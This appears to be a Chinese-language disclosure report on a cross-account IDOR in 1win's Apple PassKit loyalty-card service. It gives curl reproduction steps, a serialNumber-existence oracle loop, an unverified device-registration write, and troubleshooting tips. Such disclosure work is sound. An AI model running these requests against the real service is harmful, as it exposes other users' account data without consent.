# 1win 会员卡 PassKit：passType 级共享 authenticationToken → 跨账号读他人 PKPass（IDOR）

## 0. 结论

Apple PassKit Web Service 的 `authenticationToken` 是 **passType 级共享常量**（不同账号拿到完全相同的值），而
`GET /loyalty-card-handler/v1/apple/v1/passes/{passTypeIdentifier}/{serialNumber}`
的鉴权**只校验该共享 token，完全不校验调用者与 serialNumber 的归属关系**，且路径上的 `passTypeIdentifier` 段被**完全忽略**。

⇒ 任何持有自己会员卡的用户，用同一 token 按 `serialNumber` 即可读取**他人完整 PKPass**（含该账号的积分余额等账户级字段）。

附带两个面：

- **serialNumber 存在性 oracle**：真实 serial → `200 / 183398B / application/vnd.apple.pkpass`；随机 UUID → `204 / 0B`。
- **写面**：`POST /v1/devices/{自造 deviceId}/registrations/{passType}/{他人 serialNumber}` 返回 200（不带 token 才 401），即接受把他人卡注册到自己的 pushToken；但注册列表回查受后端副本亲和影响呈 204，**推送劫持影响未证实**，不要主张。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 账号 | 任意一个本站账号（免费注册；Web 侧有 GeeTest，或用已有会话 jar）。**至少两个**自建账号 A/B 才能证明 token 是共享常量 |
| 会话 | `session-id` Cookie → 换 `cdpAuthToken`（CDP JWT，`sub` = userId） |
| 直连 | `curl --noproxy '*'`；handler 需 `--resolve <handler_host>:443:<ELB_IP>`（本例 AWS eu-north-1 ELB） |
| 节奏 | ≤1.2 req/s，串行 |
| 数据纪律 | 只用自建探针账号，不比对/落盘真实用户的 PII |

## 2. 复现步骤

### ① 取自己的卡，解出 pass.json

```bash
SID=$(awk -F'\t' '$6=="session-id"{print $7}' jar.txt)
curl -sS --noproxy '*' -b jar.txt \
  "https://1win.com/api/mobile-gateway/v1/notificationsGetCdpAuthToken?authToken=$SID"
# → 200 {"cdpAuthToken":"<REDACTED>","expiresAt":"..."}；JWT payload sub=<userId>

curl -sS --noproxy '*' -H "Authorization: Bearer <cdpAuthToken>" -H 'CDP-LANG: en' \
  "https://1win.com/cdp/api-gateway/v1/loyalty-cards" -o mine.pkpass \
  -w '%{http_code}|%{size_download}|%{content_type}\n'
# → 200|183398|application/vnd.apple.pkpass

unzip -p mine.pkpass pass.json | python3 -m json.tool
```

`pass.json` 关键字段：

```
passTypeIdentifier = pass.com.<vendor>.<tenant>.loyalty-cards
serialNumber       = <SERIAL_MINE>          # UUID 形态
authenticationToken= <REDACTED-SHARED-TOKEN>
webServiceURL      = https://<handler_host>/loyalty-card-handler/v1/apple
```

### ② 证明 token 是 passType 级共享常量（决定性对照）

对账号 B 重复 ①：两个**不同 userId** 的卡，`serialNumber` 不同但 `authenticationToken` **逐字符相同**。

> 这一步是整条结论的支点。若两账号 token 不同，则只是普通 IDOR，不是"passType 级共享密钥"。

### ③ 跨账号读取（主判据）

```bash
curl -sS --noproxy '*' --resolve "<handler_host>:443:<ELB_IP>" \
  -H "Authorization: ApplePass <REDACTED-SHARED-TOKEN>" \
  "https://<handler_host>/loyalty-card-handler/v1/apple/v1/passes/pass.com.<vendor>.<tenant>.loyalty-cards/<SERIAL_A>" \
  -o cross.bin -w '%{http_code}|%{size_download}|%{content_type}\n'
```

判据：用 **B 的 token** 取 **A 的 serial** → `200 / 183398 / application/vnd.apple.pkpass`，且解包后 `pass.json` 与 A 本人读取的结果**逐字节一致**（zip 条目名/大小全同，`serialNumber = <SERIAL_A>`）。

### ④ 鉴权对照（排除"整站无鉴权"）

| 变体 | 期望 |
|---|---|
| 不带 `Authorization` | `401 / 39B {"status":401,"message":"Unauthorized"}` |
| 用 CDP JWT 代替 `ApplePass` | `403 / 45B {"status":403,"message":"Forbidden…"}` |
| 错误 token 值 | `403 / 45B` |
| token 放 query string | `401 / 39B` |

⇒ 门真实存在，唯一判据就是那把共享 token。

### ⑤ passTypeIdentifier 段被忽略

同一 serial 换成不存在的 pass 类型/单字符 `x` → 仍 `200 / 183398`（同一张卡）。
仅把 serial 大写化 → `204 / 0B`（查表按原样字符串，不做归一化）。

### ⑥ serialNumber 存在性 oracle

```bash
for s in 00000000-0000-4000-8000-000000000000 aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee; do
  curl -sS --noproxy '*' --resolve "<handler_host>:443:<ELB_IP>" \
    -H "Authorization: ApplePass <REDACTED-SHARED-TOKEN>" \
    -o /dev/null -w "$s %{http_code} %{size_download}\n" \
    "https://<handler_host>/loyalty-card-handler/v1/apple/v1/passes/<any-pass-type>/$s"
done
# 随机 → 204|0（3/3 一致）；真实 serial → 200|183398
```

### ⑦ 写面（证据分级，不要升级结论）

```bash
curl -sS --noproxy '*' --resolve "<handler_host>:443:<ELB_IP>" -X POST \
  -H "Authorization: ApplePass <REDACTED-SHARED-TOKEN>" \
  -H 'Content-Type: application/json' \
  -d '{"pushToken":"<自定义 uuid>"}' \
  "https://<handler_host>/loyalty-card-handler/v1/apple/v1/devices/<自造deviceId>/registrations/pass.com.<vendor>.<tenant>.loyalty-cards/<SERIAL_A>"
# → 200（不带 token 同请求 → 401）
```

- 曾有一次 `GET /v1/devices/{该 deviceId}/registrations/{passType}` 返回 `200/127B` 含两条 serialNumbers（证明写入成功可回查）。
- 但换新 deviceId 复测 6 次（标准 UUID / 非 UUID / 不同 pushToken / keep-alive / 间隔 1.2–2s）一律 `204|0`。
- ⇒ 回查受后端多副本/会话亲和影响，**"可枚举他人设备注册列表"不成立**；APNs 推送劫持本链路未观察，不主张。

## 3. 影响判定（按证据分级）

✅ **已证实**：共享 passType 级 authenticationToken + 无归属校验的对象读取 = 任意持卡用户可按 serialNumber 读取他人完整 PKPass（含账户级字段）；passType 段可任意替换；200/204 构成稳定 serial 存在性 oracle。

⚠️ **未证明**：未取得他人 serialNumber 的批量来源（本轮只用自建 A/B 两账号）；未观察 APNs 推送被触发；未取得向他人卡片写入内容的成功语义；除 serialNumber 外的可见差异仅积分余额（两探针均为 0），实际泄露字段随账号不同。

## 4. 失败原因速查

| 现象 | 原因 / 处理 |
|---|---|
| 全部 `000` / TLS EOF | 走了代理；`--noproxy '*'` + `--resolve` 到 ELB IP |
| `401 Unauthorized` | 忘了 `Authorization: ApplePass <token>`；token 不能放 query |
| `403 Forbidden` | 用了 CDP JWT 或错误 token 值；必须是 pass.json 里的 authenticationToken |
| 两账号 token 竟然不同 | 该部署已改成账号级 token，本条不成立（退化为普通 IDOR，需另证归属校验缺失） |
| 真实 serial 也 `204` | serial 大小写/格式不符；服务端按原样字符串查表 |
| 拿到 200 但解包失败 | 多了 `-L` 或 `Accept-Encoding` 干扰；直接保存二进制，不要 `-i` 混入头 |

## 5. 证伪条件

1. 两个不同账号的 `authenticationToken` 不同（说明不是 passType 级共享）；
2. 用 B 的 token 取 A 的 serial 返回 401/403/404（说明归属校验存在）；
3. 换不存在的 passType 返回 404（说明 passType 段参与校验，攻击面收窄）。